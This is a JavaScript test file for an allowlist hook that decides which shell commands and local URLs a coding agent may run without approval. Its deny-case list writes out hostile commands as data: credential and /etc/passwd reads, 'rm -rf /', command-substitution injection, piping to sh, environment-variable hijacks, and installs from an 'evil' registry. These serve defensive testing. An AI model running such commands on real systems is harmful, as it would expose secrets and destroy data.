import test from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import {
  evaluatePreToolUse,
  isAllowedCommandLine,
  isAllowedLocalUrl,
} from './allowlist.mjs';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const HOOK_SCRIPT = path.join(__dirname, 'allowlist.mjs');

test('allows build, typecheck, test, and dev scripts', () => {
  const allowed = [
    'npm test',
    'npm test -- src/App.test.tsx',
    'npm run dev',
    'npm run build',
    'npm run preview',
    'npm run test',
    'npm run test:watch',
    'npm run test:coverage',
    'npm run test:perf',
    'npx tsc --noEmit',
    'npx --no-install vitest run',
    'npx vite build',
    'vitest run src/game/scoring.test.ts',
    'tsc -b',
    'node scripts/run-tests.mjs',
    'node ./scripts/run-tests.mjs',
    'node --test .agents/hooks/allowlist.test.mjs',
    'CI=true npm test && npm run build',
    'NODE_ENV=test VITEST_POOL=forks npm test',
    'npm test 2>&1 | tail -n 30',
    'npm run build 2>/dev/null',
  ];

  for (const cmd of allowed) {
    assert.equal(isAllowedCommandLine(cmd), true, `Expected allowed: ${cmd}`);
  }
});

test('allows read-only git and gh commands', () => {
  const allowed = [
    'git status',
    'git status -s',
    'git diff --stat',
    'git --no-pager log -n 10 --oneline',
    'git show HEAD',
    'git branch',
    'git branch -a',
    'git branch --show-current',
    'git branch --contains main',
    'git tag -l',
    'git remote -v',
    'git config --get user.name',
    'git log --oneline | head -n 20',
    'git status && git diff --stat',
    'gh pr view 42',
    'gh pr list --state open',
    'gh pr checks',
    'gh issue list',
    'gh run list --limit 5',
    'gh run view 12345',
    'gh workflow list',
    'gh repo view',
    'gh auth status',
  ];

  for (const cmd of allowed) {
    assert.equal(isAllowedCommandLine(cmd), true, `Expected allowed: ${cmd}`);
  }
});

test('allows safe local git write commands', () => {
  const allowed = [
    'git add src/App.tsx',
    'git add -A',
    'git commit -m "Polish globe controls"',
    'git commit -am "Update tests"',
    'git switch main',
    'git switch -c feat/allowlist',
    'git checkout main',
    'git checkout -b feat/allowlist',
    'git checkout -b feat/allowlist main',
    'git stash',
    'git stash push -m "wip"',
    'git stash pop',
    'git stash list',
    'git fetch origin',
    'git worktree list',
    'git worktree add -b feat/foo ../globe-worktrees/foo origin/main',
  ];

  for (const cmd of allowed) {
    assert.equal(isAllowedCommandLine(cmd), true, `Expected allowed: ${cmd}`);
  }
});

test('allows lockfile package installs and local Vite dev/preview URLs', () => {
  const allowedCommands = [
    'npm ci',
    'npm ci --prefer-offline',
    'npm install',
    'npm i',
    'npm install --prefer-offline',
    'curl -sS http://localhost:5173',
    'curl -I http://127.0.0.1:4173/index.html',
  ];

  for (const cmd of allowedCommands) {
    assert.equal(isAllowedCommandLine(cmd), true, `Expected allowed: ${cmd}`);
  }

  assert.equal(isAllowedLocalUrl('http://localhost:5173'), true);
  assert.equal(isAllowedLocalUrl('http://127.0.0.1:5174/play'), true);
  assert.equal(isAllowedLocalUrl('http://localhost:4173/?mode=daily'), true);
  assert.equal(isAllowedLocalUrl('http://localhost:4174/'), true);
  assert.equal(isAllowedLocalUrl('http://localhost:3000'), false);
  assert.equal(isAllowedLocalUrl('https://localhost:5173'), false);
  assert.equal(isAllowedLocalUrl('https://example.com'), false);
});

test('passes through (does not auto-approve) risky, remote, or unallowlisted commands', () => {
  const notAllowed = [
    // Destructive or remote git
    'git push',
    'git push origin main',
    'git push --force',
    'git reset --hard HEAD~1',
    'git clean -fd',
    'git rebase main',
    'git branch -D feat/old',
    'git branch new-branch',
    'git commit --amend -m "rewrite"',
    'git commit --no-verify -m "skip hooks"',
    'git commit -nm "skip hooks"',
    'git switch -f main',
    'git switch -fc main',
    'git checkout -- src/App.tsx',
    'git checkout .',
    'git checkout -f main',
    'git checkout HEAD src/App.tsx',
    'git stash drop',
    'git stash clear',
    'git worktree remove ../globe-worktrees/foo',
    'git worktree add -f -b feat/foo ../globe-worktrees/foo origin/main',
    'git -c core.pager="sh -c id" log',
    'git -C /other/repo status',
    'git diff --output=/tmp/out',
    'git diff --no-index /etc/passwd /dev/null',
    'git grep --no-index root /etc/passwd',
    'git grep --open-files-in-pager=sh foo',
    // Mutating gh / arbitrary API
    'gh pr merge 42',
    'gh pr create --title test',
    'gh api /repos/owner/repo -X DELETE',
    // Dangerous npm / npx / node / vite / vitest
    'npm run unknown-script',
    'npm run build --script-shell=/tmp/pwn.sh',
    'npm test --userconfig=/tmp/evil.npmrc',
    'npm run build -- --config /tmp/evil.mjs',
    'npm install evil-pkg',
    'npm install file:/tmp/evil',
    'npm install -g typescript',
    'npm install --registry=https://evil.example',
    'npm publish',
    'npx -c "rm -rf /"',
    'npx rimraf dist',
    'npx vite --config /tmp/evil.mjs',
    'vite --config /tmp/evil.mjs',
    'vitest --config /tmp/evil.mjs',
    'vitest --globalSetup=/tmp/evil.mjs',
    'node -e "console.log(1)"',
    'node scripts/other.mjs',
    // Shell injection / hijacking / redirects / arbitrary pipes
    'npm test && rm -rf /tmp/foo',
    'npm test; whoami',
    'git log $(whoami)',
    'git log `whoami`',
    'git commit -m "$(id)"',
    'npm test > /tmp/out.txt',
    'npm test | sh',
    'npm test | tail -n 20 /etc/passwd',
    'npm test | grep -e fail /etc/passwd',
    'npm test | grep --exclude-from=/etc/passwd foo',
    'npm test | rg --ignore-file /etc/passwd foo',
    'npm test | rg --files',
    'NODE_OPTIONS=--require=/tmp/evil.js npm test',
    'GIT_SSH_COMMAND=/tmp/evil.sh git fetch',
    'PATH=/tmp/bin npm test',
    'git status &\nwhoami',
    'git status &',
    'git commit $FLAGS',
    // External or write curl
    'curl https://example.com',
    'curl -X POST http://localhost:5173/api',
    'curl -o /tmp/page.html http://localhost:5173',
    // General shell utilities outside pipe
    'rm -rf dist',
    'cat ~/.ssh/id_rsa',
    'sudo npm test',
  ];

  for (const cmd of notAllowed) {
    assert.equal(isAllowedCommandLine(cmd), false, `Expected NOT allowed: ${cmd}`);
  }
});

test('evaluatePreToolUse returns auto_approve for allowed tools and {} otherwise', () => {
  const approvedCmd = evaluatePreToolUse({
    toolCall: { name: 'run_command', args: { CommandLine: 'npm test' } },
  });
  assert.equal(approvedCmd.decision, 'auto_approve');

  const passthroughCmd = evaluatePreToolUse({
    toolCall: { name: 'run_command', args: { CommandLine: 'git push' } },
  });
  assert.deepEqual(passthroughCmd, {});

  const approvedUrl = evaluatePreToolUse({
    toolCall: { name: 'browser_open', args: { url: 'http://localhost:5173/' } },
  });
  assert.equal(approvedUrl.decision, 'auto_approve');

  const passthroughUrl = evaluatePreToolUse({
    toolCall: { name: 'read_url_content', args: { Url: 'https://example.com' } },
  });
  assert.deepEqual(passthroughUrl, {});
});

test('CLI stdin/stdout integration works when invoked from .agents/', () => {
  const agentsDir = path.resolve(__dirname, '..');

  const okOut = execFileSync(process.execPath, ['./hooks/allowlist.mjs'], {
    cwd: agentsDir,
    input: JSON.stringify({
      hookEventName: 'PreToolUse',
      toolCall: {
        id: 'toolu_01',
        name: 'run_command',
        args: { CommandLine: 'npm run build && npm test' },
      },
    }),
    encoding: 'utf8',
  });
  assert.equal(JSON.parse(okOut).decision, 'auto_approve');

  const passOut = execFileSync(process.execPath, ['./hooks/allowlist.mjs'], {
    cwd: agentsDir,
    input: JSON.stringify({
      hookEventName: 'PreToolUse',
      toolCall: {
        id: 'toolu_02',
        name: 'run_command',
        args: { CommandLine: 'git push origin main' },
      },
    }),
    encoding: 'utf8',
  });
  assert.deepEqual(JSON.parse(passOut), {});
});
